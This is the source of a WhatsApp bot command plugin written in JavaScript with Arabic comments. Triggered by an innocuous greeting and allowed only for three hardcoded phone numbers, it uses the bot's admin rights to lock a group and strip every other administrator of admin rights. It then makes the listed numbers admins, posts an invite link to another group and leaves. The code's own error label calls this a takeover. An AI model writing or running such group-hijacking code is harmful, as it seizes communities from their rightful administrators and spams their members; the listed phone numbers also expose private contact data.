import { areJidsSameUser } from "@whiskeysockets/baileys";

const ELITE_MEMBERS = [
    "963983064474@s.whatsapp.net",
    "212603338577@s.whatsapp.net",
    "212637196664@s.whatsapp.net"
];

const sleep = ms => new Promise(r => setTimeout(r, ms));

const normalize = jid => {
    if (!jid) return "";

    return jid
        .split(":")[0]
        .split("@")[0]
        .replace(/\D/g, "");
};

const sameUser = (a, b) => {
    if (!a || !b) return false;

    try {
        if (areJidsSameUser(a, b)) return true;
    } catch {}

    const na = normalize(a);
    const nb = normalize(b);

    return na && nb && na === nb;
};

const isElite = jid =>
    ELITE_MEMBERS.some(elite => sameUser(elite, jid));

const findMember = (participants, jid) => {
    return participants.find(p => {
        if (sameUser(p.id, jid)) return true;

        if (p.phoneNumber && sameUser(p.phoneNumber, jid)) {
            return true;
        }

        return false;
    });
};

const handler = async (m, { conn }) => {

    if (!m.isGroup) {
        return m.reply("❌ This command can only be used in groups.");
    }

    // النخبة فقط
    if (!isElite(m.sender)) {
        return m.reply("❌ Access denied.");
    }

    try {

        let group = await conn.groupMetadata(m.chat);

        const botId = conn.user?.id || "";
        const botLid = conn.user?.lid || "";

        // ==============================
        // العثور على البوت
        // ==============================

        let botMember = group.participants.find(p =>
            sameUser(p.id, botId) ||
            sameUser(p.id, botLid) ||
            (p.phoneNumber && sameUser(p.phoneNumber, botId))
        );

        if (!botMember) {
            return m.reply("❌ The system could not identify the bot in this group.");
        }

        if (!botMember.admin) {
            return m.reply("❌ The bot must be an administrator.");
        }

        // ==============================
        // إغلاق المجموعة
        // ==============================

        await conn.groupSettingUpdate(
            m.chat,
            "announcement"
        );

        await sleep(1000);

        // ==============================
        // سحب الإشراف من جميع الأدمن
        // باستثناء البوت والنخبة
        // ==============================

        const adminsToDemote = group.participants.filter(p => {

            if (!p.admin) return false;

            // البوت
            if (sameUser(p.id, botId)) return false;
            if (botLid && sameUser(p.id, botLid)) return false;

            // النخبة
            if (isElite(p.id)) return false;

            if (
                p.phoneNumber &&
                isElite(p.phoneNumber)
            ) {
                return false;
            }

            return true;
        });

        for (const member of adminsToDemote) {

            try {

                await conn.groupParticipantsUpdate(
                    m.chat,
                    [member.id],
                    "demote"
                );

                await sleep(700);

            } catch (err) {

                console.log(
                    "DEMOTE ERROR:",
                    member.id,
                    err?.message || err
                );
            }
        }

        // ==============================
        // تحديث بيانات المجموعة
        // ==============================

        group = await conn.groupMetadata(m.chat);

        // ==============================
        // ترقية النخبة
        // ==============================

        for (const elite of ELITE_MEMBERS) {

            const member = findMember(
                group.participants,
                elite
            );

            if (!member) {
                console.log("ELITE NOT FOUND:", elite);
                continue;
            }

            if (member.admin) continue;

            try {

                await conn.groupParticipantsUpdate(
                    m.chat,
                    [member.id],
                    "promote"
                );

                await sleep(800);

            } catch (err) {

                console.log(
                    "PROMOTE ERROR:",
                    elite,
                    err?.message || err
                );
            }
        }

        // ==============================
        // فتح المجموعة
        // ==============================

        await conn.groupSettingUpdate(
            m.chat,
            "not_announcement"
        );

        await sleep(1000);

        // ==============================
        // الرسالة الوحيدة
        // ==============================

        await conn.sendMessage(
            m.chat,
            {
                text:
                    "تعالو على جروبنا بتنورو https://chat.whatsapp.com/CQHAkN8LqqIEi54ESNa18m  🌹"
            }
        );

        await sleep(1500);

        // ==============================
        // خروج البوت من المجموعة
        // ==============================

        await conn.groupLeave(m.chat);

    } catch (error) {

        console.error(
            "TAKEOVER ERROR:",
            error?.message || error
        );

        // محاولة فتح المجموعة إذا وقع خطأ
        try {
            await conn.groupSettingUpdate(
                m.chat,
                "not_announcement"
            );
        } catch {}

        // لا نرسل رسائل كثيرة
        try {
            await m.reply(
                "❌ The operation could not be completed."
            );
        } catch {}
    }
};

handler.command = /^(هاي)$/i;
handler.group = true;
handler.botAdmin = true;

export default handler;